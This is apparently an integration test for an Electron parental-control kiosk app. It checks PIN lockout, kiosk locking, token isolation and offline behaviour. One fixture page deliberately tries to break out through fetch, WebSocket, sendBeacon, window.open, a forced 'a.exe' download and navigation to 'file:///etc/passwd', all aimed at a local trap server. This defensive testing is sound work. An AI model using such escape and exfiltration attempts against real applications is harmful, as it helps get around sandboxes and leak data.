// The laptop app, for real: Electron on an X display, against a real server. Skipped where either is missing.
import test from 'node:test'; import assert from 'node:assert/strict'; import fs from 'node:fs'; import http from 'node:http'; import net from 'node:net'; import os from 'node:os'; import path from 'node:path'; import { type ChildProcess, spawn, spawnSync } from 'node:child_process';
import { createApp } from '../../server/app.ts'; import { folder, manifest, PASSWORD } from '../lib/harness.ts';

const root = path.resolve(import.meta.dirname, '../..'), client = path.join(root, 'client'), exe = process.env.ELECTRON ?? path.join(client, 'node_modules/electron/dist/electron');
const skip = !fs.existsSync(exe) ? 'no Electron here' : !process.env.DISPLAY ? 'no display here' : false, until = async (what: string, f: () => unknown, ms = 9000) => { const end = Date.now() + ms; let last: unknown; for (;;) { try { if ((last = await f())) return last as any; } catch (e) { last = e; } if (Date.now() > end) throw new Error(`${what}: ${last}`); await new Promise((r) => setTimeout(r, 100)); } };

/** A door in front of the server: it can be shut, and it notes which requests carried the laptop's token. */
async function door(to: number) {
  const seen: { url: string; token: boolean }[] = [], open = new Set<net.Socket>(); let port = 0, s: net.Server;
  const start = () => new Promise<void>((ok) => { s = net.createServer((a) => { const b = net.connect(to, '127.0.0.1'); for (const [x, y] of [[a, b], [b, a]]) { open.add(x); x.on('error', () => y.destroy()); x.on('close', () => { open.delete(x); y.destroy(); }); x.pipe(y); } a.on('data', (d) => { for (const m of String(d).matchAll(/^(?:GET|POST|PUT|DELETE) (\S+) HTTP\/1\.1\r\n([\s\S]*?)\r\n\r\n/gm)) seen.push({ url: m[1], token: /^x-famnet-device:/im.test(m[2]) }); }); }).listen(port, '127.0.0.1', () => { port = (s.address() as net.AddressInfo).port; ok(); }); });
  const shut = () => new Promise<void>((ok) => { s.close(() => ok()); open.forEach((x) => x.destroy()); }); await start(); return { seen, start, shut, get port() { return port; } };
}
async function stage(t: any) {
  const data = fs.mkdtempSync(path.join(os.tmpdir(), 'fam-cl-')), home = path.join(data, 'home'), built = path.join(data, 'built'); fs.mkdirSync(built); fs.mkdirSync(home);
  const leaks: string[] = [], trap = http.createServer((q, r) => { leaks.push(q.url!); r.end('trap'); }); await new Promise<void>((ok) => trap.listen(0, '127.0.0.1', ok)); const T = `127.0.0.1:${(trap.address() as net.AddressInfo).port}`;
  folder(built, manifest('hostile', 3, 16), { 'index.html': `<h1>hostile</h1><img src="http://${T}/img"><link rel="preconnect" href="http://${T}"><script>
    const tries = [() => fetch('http://${T}/fetch', { mode: 'no-cors' }), () => new WebSocket('ws://${T}/ws'), () => window.open('http://${T}/open'), () => (top.location = 'http://${T}/top'), () => navigator.sendBeacon('http://${T}/beacon', 'x'), () => fetch('/api/device/app'), () => { const a = document.createElement('a'); a.href = 'http://${T}/a.exe'; a.download = 'a.exe'; document.body.append(a); a.click(); }, () => { const a = document.createElement('a'); a.href = '/__parent'; a.target = '_top'; document.body.append(a); a.click(); }, () => (location = 'file:///etc/passwd')];
    tries.forEach((f, i) => setTimeout(() => { try { Promise.resolve(f()).catch(() => {}); } catch {} }, i * 80)); setTimeout(() => (location = 'http://${T}/self'), 900);</script>` });
  const { app, ctx } = await createApp({ data: path.join(data, 'srv'), builtin: built, env: {}, quiet: true } as never); await app.listen({ port: 0, host: '127.0.0.1' }); const d = await door((app.server.address() as net.AddressInfo).port);
  let cookie = ''; const api = async (method: 'GET' | 'POST' | 'PUT' | 'DELETE', url: string, payload?: object) => { const r = await app.inject({ method, url, payload, headers: { cookie } }); const c = [r.headers['set-cookie'] ?? []].flat().map((x) => x.split(';')[0]); if (c.length) cookie = c.join('; '); assert.ok(r.statusCode < 300, `${url} ${r.body}`); return r.json(); };
  await api('POST', '/api/public/setup', { code: ctx.setupCode(), username: 'P', password: PASSWORD }); const kid = (await api('POST', '/api/admin/profiles', { nickname: 'Pip', avatar: 'fox', birthday: `${new Date().getFullYear() - 5}-01-01`, groupId: 'g3', overrides: { hours: Array(7).fill([0, 1440]) } })).id;
  const code = async () => (await api('POST', '/api/admin/devices/code', { name: 'Red laptop', profileIds: [kid] })).code as string, dir = path.join(data, 'app'); let running: ChildProcess | null = null;
  const launch = async (...args: string[]) => {
    // DevTools are off in the app, so the test talks to its main process through Node's debug port. The packaged app has that switched off too.
    const e = spawn(exe, ['--inspect=0', client, `--user-data-dir=${dir}`, ...args], { stdio: ['ignore', 'ignore', 'pipe'], env: { ...process.env, HOME: home, XDG_CONFIG_HOME: path.join(home, '.config'), WAYLAND_DISPLAY: '' } }); running = e; let log = ''; e.stderr!.on('data', (x) => (log += x));
    let code: number | null = null, out = false; e.once('exit', (c) => { code = c; out = true; }); const gone = async (ms = 9000) => { await until('the app closes', () => out, ms).catch(async (e) => { throw new Error(`${e.message}. It says: ${await js('shell', 'document.body.innerText').catch(String)}`); }); return code; }, url = await until('the app starts', () => /Debugger listening on (ws:\S+)/.exec(log)?.[1]), ws = new WebSocket(url); await new Promise((ok, no) => { ws.onopen = ok; ws.onerror = no; });
    let n = 0; const wait = new Map<number, [(v: any) => void, (e: Error) => void]>(); ws.onmessage = (m) => { const r = JSON.parse(String(m.data)), w = wait.get(r.id); if (!w) return; wait.delete(r.id); const x = r.result?.exceptionDetails; if (r.error || x) w[1](new Error(r.error?.message ?? x.exception?.description ?? x.text)); else w[0](r.result.result.value); }; e.stderr!.on('data', (x) => { if (/Waiting for the debugger/.test(String(x))) ws.close(); }); const closed = () => new Error(`the app closed (${out ? code : 'still running'}) ${log.split('\n').filter((l) => !/dbus|NODE_OPT|Debugger|help, see|dconf|^$/.test(l)).slice(-3).join(' | ').slice(0, 500)}`); ws.onclose = () => wait.forEach(([, no]) => no(closed()));
    const main = (code: string): Promise<any> => new Promise((ok, no) => { if (ws.readyState !== 1) return no(closed()); wait.set(++n, [ok, no]); ws.send(JSON.stringify({ id: n, method: 'Runtime.evaluate', params: { expression: `(async () => { const { webContents, BrowserWindow, session } = process.getBuiltinModule('module').createRequire(${JSON.stringify(client + '/')})('electron'); ${code} })()`, awaitPromise: true, returnByValue: true } })); });
    const js = (who: 'shell' | 'page' | 'hotel', code: string) => main(`const x = webContents.getAllWebContents().filter((k) => !k.isDestroyed()), s = x.find((k) => k.getURL().startsWith('file:')), rest = x.filter((k) => k !== s), w = ${JSON.stringify(who)}; return (w === 'shell' ? s : rest.find((k) => k.session.isPersistent() === (w === 'page'))).executeJavaScript(${JSON.stringify(code)}, true);`);
    const facts = () => js('shell', "famnet.call('facts').then((r) => r.value)"), says = (who: 'shell' | 'page' | 'hotel', x: RegExp) => { let now = ''; return until(`${who} should say ${x}`, async () => x.test((now = await js(who, 'document.body.innerText')))).catch((e) => { throw new Error(`${e.message}. It says: ${now.replace(/\s+/g, ' ').slice(0, 300)}`); }); };
    const press = (text: string, who: 'shell' | 'page' = 'shell') => until(`press ${text}`, () => js(who, `(() => { const b = [...document.querySelectorAll('button, a')].find((x) => (x.getAttribute('aria-label') ?? x.innerText).trim().startsWith(${JSON.stringify(text)}) && !x.disabled); b?.click(); return !!b; })()`));
    const pin = async (p: string): Promise<void> => { for (const k of p) await press(k); await press('OK').catch(() => {}); }; return { e, js, facts, says, press, pin, gone, win: (f: string) => main(`const w = BrowserWindow.getAllWindows()[0]; return ${f};`), main }; };
  t.after(async () => { try { running?.kill('SIGKILL'); } catch { /* already gone */ } await d.shut().catch(() => {}); trap.close(); trap.closeAllConnections(); await app.close(); fs.rmSync(data, { recursive: true, force: true }); });
  const setup = async (l: Awaited<ReturnType<typeof launch>>, address: string, c: string) => { await until('the form', () => l.js('shell', `(() => { const [a, c] = document.querySelectorAll('input'); if (!c) return false; a.value = ${JSON.stringify(address)}; c.value = ${JSON.stringify(c)}; document.querySelector('form').requestSubmit(); return true; })()`)); };
  return { api, code, d, kid, launch, setup, leaks, T, home, file: path.join(dir, 'famnet.json'), app };
}

test('locked laptop: set up, stay in, get out only with the PIN', { skip, timeout: 100_000 }, async (t) => {
  const s = await stage(t); let l = await s.launch('--locked');
  await s.setup(l, 'http://famnet.example.com', '123456'); await l.says('shell', /has to start with https/); await s.setup(l, `127.0.0.1:${s.d.port}`, await s.code()); await l.says('shell', /Set a parent PIN first/);
  await s.api('PUT', '/api/admin/app/pin', { pin: '246810' }); await s.setup(l, `127.0.0.1:${s.d.port}`, await s.code()); assert.equal(await l.gone(), 75, 'the session starts it again, now with only one address allowed');
  assert.equal(fs.statSync(s.file).mode & 0o777, 0o600); assert.doesNotMatch(fs.readFileSync(s.file, 'utf8'), /246810/);

  l = await s.launch('--locked'); await l.says('page', /Parents/); assert.equal((await s.api('GET', '/api/admin/devices'))[0].kind, 'client'); assert.equal(await l.win('w.isKiosk()'), true);
  await until('version noted', async () => /^0\.\d/.test((await s.api('GET', '/api/admin/devices'))[0].appVersion ?? ''));

  // A page that tries every door.
  await l.press('Pip', 'page'); await until('home', () => l.js('page', "!!document.querySelector('.card')")); await l.js('page', "location.href = '/site/hostile/'").catch(() => {}); await until('it ran', () => s.d.seen.some((x) => /^\/c\/.*hostile\/index\.html|^\/c\/.*hostile\/$/.test(x.url))); await new Promise((r) => setTimeout(r, 1800));
  assert.deepEqual(s.leaks, []); assert.match(await l.js('page', 'location.href'), new RegExp(`^http://127\\.0\\.0\\.1:${s.d.port}/`)); assert.equal((await l.facts()).view, null, 'a game cannot open the parents screen');
  assert.ok(s.d.seen.some((x) => x.token)); assert.deepEqual(s.d.seen.filter((x) => x.url.startsWith('/c/') && x.token), [], 'games never carry the laptop token');
  await l.js('page', `fetch('http://${s.T}/x', { mode: 'no-cors' }).catch(() => {}); window.open('http://${s.T}/y'); location.href = 'http://${s.T}/z'`); await l.js('page', "location.href = 'file:///etc/passwd'"); await new Promise((r) => setTimeout(r, 400)); assert.deepEqual(s.leaks, []);

  // Closing asks for the PIN. Guessing gets slow, and nothing behind it answers without it.
  await l.win('w.close()'); await l.says('shell', /Type the parent PIN/); for (const x of ['quit', 'change', 'hotel', 'wifi', 'update']) assert.match(await l.js('shell', `famnet.call('${x}', {}).then((r) => r.error)`), /PIN first/, x); assert.equal(await l.js('page', 'typeof famnet'), 'undefined');
  await l.press('Back'); await until('back', async () => (await l.facts()).view === null); await l.js('page', "location.href = '/__parent'"); await l.says('shell', /Type the parent PIN/);
  for (let i = 0; i < 4; i++) { await l.pin('111111'); await l.says('shell', /not the PIN/); await until('ready', () => l.js('shell', "!document.querySelector('.dots .on')")); } await l.pin('111111'); await l.says('shell', /Too many tries. Wait \d+ seconds/);
  assert.equal((await l.js('shell', "famnet.call('pin', { pin: '246810' })")).value.ok, false, 'the right PIN waits too');
  l.e.kill('SIGKILL'); await l.gone(); l = await s.launch('--locked'); await l.says('page', /Pip|Parents|Mine/); await l.win('w.close()'); await l.says('shell', /Too many tries/, );
  l.e.kill('SIGTERM'); assert.equal(await l.gone(), 0, 'shutting the laptop down is never blocked');

  const f = JSON.parse(fs.readFileSync(s.file, 'utf8')); fs.writeFileSync(s.file, JSON.stringify({ ...f, fails: null })); l = await s.launch('--locked'); await l.says('page', /Pip|Parents|Mine/); await l.win('w.close()'); await l.says('shell', /Type the parent PIN/); await l.pin('246810'); await l.says('shell', /Hotel Wi-Fi/); await l.says('shell', /Red laptop/);
  await l.press('Version'); await l.says('shell', /What's new/); await l.press('Back'); await l.press('Sign out'); assert.equal(await l.gone(), 0);
});

test('away from home: offline, hotel Wi-Fi, removed, and options from Admin', { skip, timeout: 100_000 }, async (t) => {
  const s = await stage(t); await s.api('PUT', '/api/admin/app/pin', { pin: '246810' }); let l = await s.launch('--locked'); await s.setup(l, `127.0.0.1:${s.d.port}`, await s.code()); await l.gone();
  await s.d.shut(); l = await s.launch('--locked'); await l.says('shell', /Can't reach FamNet/); await l.press('Parents'); await l.says('shell', /Type the parent PIN/); await l.press('Back'); await l.says('shell', /Can't reach/); await s.d.start(); await l.says('page', /Parents/); await until('covers go away', async () => (await l.facts()).view === null);

  await s.d.shut(); await l.win('w.close()'); await l.pin('246810'); await l.says('shell', /Hotel Wi-Fi/); await l.press('Hotel Wi-Fi'); assert.equal(await l.gone(), 75);
  l = await s.launch('--locked'); await l.says('shell', /Wi-Fi sign-in/); assert.equal((await l.facts()).view, 'hotel'); assert.equal(await l.win('w.isKiosk()'), true);
  const cookies = await l.main("return (await session.fromPartition('hotel').cookies.get({})).length"); assert.equal(cookies, 0); const n = s.d.seen.length; await s.d.start(); assert.equal(await l.gone(14_000), 75, 'it ends by itself once FamNet answers'); assert.ok(s.d.seen.slice(n).every((x) => !x.token), 'the token stays out of it');

  l = await s.launch('--locked'); await l.says('page', /Parents/); const [dev] = await s.api('GET', '/api/admin/devices'); await s.api('DELETE', `/api/admin/devices/${dev.id}`); await l.press('x', 'page').catch(() => {}); await until('removed', async () => (await l.facts()).view === 'removed', 24_000);
  await l.press('Parents'); await l.pin('246810'); assert.equal(await l.gone(), 75); l = await s.launch('--locked'); await l.says('shell', /Change the server or code/); await s.setup(l, `127.0.0.1:${s.d.port}`, await s.code()); assert.equal(await l.gone(), 75);
});

test('on a normal desktop: options arrive from Admin, and closing depends on them', { skip, timeout: 60_000 }, async (t) => {
  const s = await stage(t); await s.api('PUT', '/api/admin/app/pin', { pin: '246810' }); let l = await s.launch('--locked'); await s.setup(l, `127.0.0.1:${s.d.port}`, await s.code()); await l.gone();
  const [dev] = await s.api('GET', '/api/admin/devices'), start = path.join(s.home, '.config/autostart/famnet.desktop'), options = (o: object) => s.api('PUT', `/api/admin/devices/${dev.id}`, { name: 'Red laptop', profileIds: [s.kid], options: { startup: false, fullscreen: false, locked: false, ...o } });
  await options({ startup: true }); l = await s.launch(); await l.says('page', /Parents/); await until('starts with the desktop', () => fs.existsSync(start)); assert.equal(await l.win('w.isKiosk()'), false);
  await options({ locked: true }); await until('locked', () => l.win('w.isKiosk() && w.isAlwaysOnTop()'), 24_000); assert.ok(!fs.existsSync(start)); await l.win('w.close()'); await l.says('shell', /Type the parent PIN/);
  if (spawnSync('which', ['xdotool']).status === 0) { await l.press('Back'); for (const k of ['alt+F4', 'ctrl+w', 'ctrl+q', 'F11', 'ctrl+shift+i', 'Escape', 'alt+Tab']) spawnSync('xdotool', ['key', k]); await new Promise((r) => setTimeout(r, 500)); assert.equal(l.e.exitCode, null); assert.equal(await l.win('w.isKiosk() && w.isVisible() && !w.isMinimized()'), true); }
  await options({}); await until('unlocked', async () => !(await l.win('w.isKiosk()')), 24_000); await l.win('w.close()').catch(() => {}); assert.equal(await l.gone(), 0, 'an unlocked window just closes');
});
